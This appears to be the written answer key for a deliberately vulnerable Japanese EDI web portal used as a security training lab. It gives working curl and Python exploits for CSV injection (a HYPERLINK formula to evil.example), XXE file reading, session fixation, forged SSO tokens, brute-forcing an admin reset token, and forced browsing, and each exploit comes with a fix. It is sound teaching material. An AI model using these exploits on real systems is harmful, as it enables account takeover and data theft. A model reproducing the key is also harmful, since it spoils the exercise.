# Shinonome EDI Portal: Solutions (Spoilers)

This is the written answer key. The automated version is [`solutions/check_vulns.py`](solutions/check_vulns.py).

The examples use `http://127.0.0.1:5001` (Python). For Docker, use `http://127.0.0.1:8081`.

| # | Vulnerability | Proof |
|---|---|---|
| 1 | CSV injection | `=HYPERLINK(` formula appears unescaped in the exported CSV |
| 2 | XXE (upload and legacy Shift_JIS API) | `FLAG{xxe_edi_master_conf}` |
| 3 | Session fixation | attacker's session shows the victim (鈴木 部長) |
| 4 | Predictable SSO token | `FLAG{predictable_token_admin}` on `/admin` |
| 5 | Low-entropy reset token | `FLAG{predictable_token_admin}` on `/admin` |
| 6 | Forced browsing | `FLAG{forced_browsing_billing}` on `/admin/billing/edit` |

Log in as a supplier and reuse the cookie jar:
```bash
B=http://127.0.0.1:5001
curl -s -c sato.txt -d "username=sato-shoji&password=sato123" $B/login -o /dev/null
```

---

## 1. CSV injection

**Where:** `GET /billing/export.csv` (`VULN #1` in `app/app.py`)

**Bug:** Values from uploaded orders, including the free-text 備考 field, are written to the CSV as they are. Cells that start with `=`, `+`, `-` or `@` are not neutralized, so Excel or LibreOffice evaluates them as formulas when an accountant opens the export.

**Exploit:** upload a CSV (cp932) whose 備考 is a formula, then export:
```bash
printf '発注番号,品目,数量,金額,備考\nPO-900,テスト,1,100,"=HYPERLINK(""http://evil.example"",""click"")"\n' \
  | iconv -f UTF-8 -t CP932 > o.csv
curl -s -b sato.txt -F "file=@o.csv;type=text/csv" $B/orders -o /dev/null
curl -s -b sato.txt $B/billing/export.csv | iconv -f CP932 -t UTF-8 | grep HYPERLINK
```
**Result:** the exported row contains `=HYPERLINK("http://evil.example","click")` as a live formula.

**Fix:** prefix any cell that starts with `=`, `+`, `-`, `@`, tab or carriage return with a single quote (`'`), and quote every field.

---

## 2. XXE: reading an internal file

**Where:** XML order upload (`POST /orders`) and `POST /api/legacy/import` (`VULN #2`)

**Bug:** The parser (`xml.sax` with `feature_external_ges` enabled) resolves external entities. The document's base is the app folder, so the relative path `secret/edi_master.conf` resolves to the internal EDI config file. Its contents come back through the 備考 field of the parsed order.

**Exploit (upload):**
```bash
cat > o.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE d [<!ENTITY x SYSTEM "secret/edi_master.conf">]>
<orders><order><po>PO-901</po><item>x</item><qty>1</qty><amount>1</amount><note>&x;</note></order></orders>
EOF
curl -s -b sato.txt -F "file=@o.xml;type=text/xml" $B/orders | grep -o 'FLAG{[^}]*}'
```
**Exploit (legacy API, Shift_JIS):** change the declaration to `encoding="Shift_JIS"`, encode the body as cp932, and send it raw:
```bash
sed 's/UTF-8/Shift_JIS/' o.xml | iconv -f UTF-8 -t CP932 > o-sjis.xml
curl -s -b sato.txt -H "Content-Type: application/xml" --data-binary @o-sjis.xml $B/api/legacy/import | grep -o 'FLAG{[^}]*}'
```
**Result:** `FLAG{xxe_edi_master_conf}`, along with the fake EDI host and credentials.

**Fix:** disable external entities and DTDs (`feature_external_ges` / `feature_external_pes` off), or use `defusedxml`. Do the encoding conversion before parsing, but never let it turn the hardening off.

---

## 3. Session fixation

**Where:** the `EDISESSID` session handling (`VULN #3`)

**Bug:** If a request carries `?EDISESSID=<value>`, the app adopts that value as the session cookie. Logging in does not issue a new session id, so the id the attacker chose becomes an authenticated session.

**Exploit:**
1. The attacker sends the victim (`suzuki`) a login link with a fixed id: `http://127.0.0.1:5001/login?EDISESSID=fixed1234`
2. Suzuki logs in normally on that page.
3. The attacker uses the same id:
   ```bash
   curl -s "$B/profile?EDISESSID=fixed1234" | grep -o '鈴木 部長'
   ```
**Result:** the attacker sees Suzuki's profile (鈴木 部長) and can act as him, including bulk approvals.

**Fix:** accept session ids only from cookies, never from the URL. Issue a new session id on every login and privilege change. Set `HttpOnly`, `Secure` and `SameSite` on the cookie.

---

## 4. Predictable SSO token: becoming admin

**Where:** `GET /sso?token=` (`VULN #4`)

**Bug:** The legacy simple-login token is `base64("<uid>:<YYYYMMDD>")`. It has no signature or secret, and any user can see their own token on `/profile`.

**Exploit:**
```bash
curl -s -b sato.txt $B/profile | grep -o '/sso?token=[^<"]*'
# decode it: base64 -d  ->  "4:20261218"  (your uid and today's date)
TOKEN=$(printf '1:%s' "$(date +%Y%m%d)" | base64)       # uid 1 = admin
curl -s -c adm.txt "$B/sso?token=$TOKEN" -o /dev/null
curl -s -b adm.txt $B/admin | grep -o 'FLAG{[^}]*}'
```
The date is the server's local date. If you are in a different time zone, take the date from your own decoded token.

**Result:** `FLAG{predictable_token_admin}`.

**Fix:** use a random, single-use, short-lived token stored on the server, or sign it with a server-side secret (HMAC) that includes an expiry. Never expose it in the UI.

---

## 5. Low-entropy password reset token

**Where:** `POST /reset` (`VULN #5`)

**Bug:** The reset token is `md5(username + str(unix_seconds))[:10]`. The server's response `Date` header tells you the second the token was made, give or take clock skew, so only a handful of candidates exist.

**Exploit:** request a reset for `admin`, read the `Date` header, then try the tokens for a few seconds around it:
```python
import email.utils, hashlib, urllib.parse, urllib.request
B = "http://127.0.0.1:5001"
post = lambda d: urllib.request.urlopen(B + "/reset", urllib.parse.urlencode(d).encode())
r = post({"action": "request", "username": "admin"})
t0 = int(email.utils.parsedate_to_datetime(r.headers["Date"]).timestamp())
for t in range(t0 - 5, t0 + 3):
    tok = hashlib.md5(f"admin{t}".encode()).hexdigest()[:10]
    body = post({"action": "confirm", "username": "admin", "token": tok, "password": "Pwned!2026"}).read().decode()
    if "変更しました" in body:
        print("reset with", tok); break
```
Then log in as `admin` / `Pwned!2026` and open `/admin`.

**Result:** `FLAG{predictable_token_admin}` (the same admin page as #4).

**Fix:** generate tokens with a CSPRNG (`secrets.token_urlsafe(32)`), store only a hash, expire them quickly, allow one use, and rate-limit attempts.

---

## 6. Forced browsing: editing billing as a supplier

**Where:** `/admin/billing/edit` (`VULN #6`)

**Bug:** The link to this page appears only in the admin menu, but the route itself only checks that the user is logged in. Hiding a link is not access control.

**Exploit:**
```bash
curl -s -b sato.txt $B/admin/billing/edit | grep -o 'FLAG{[^}]*}'
curl -s -b sato.txt -d "id=1&amount=1" $B/admin/billing/edit -o /dev/null   # change BL-001 to 1 yen
```
**Result:** `FLAG{forced_browsing_billing}`, and the supplier has changed an invoice amount.

**Fix:** check the role on the server for every admin route (for example, a decorator that requires `admin`), not only in the menu template.

---

## Not vulnerable (sanity check)

The attendance bulk-approval screen (`/approvals`) checks the role correctly. Staff and suppliers cannot approve requests.
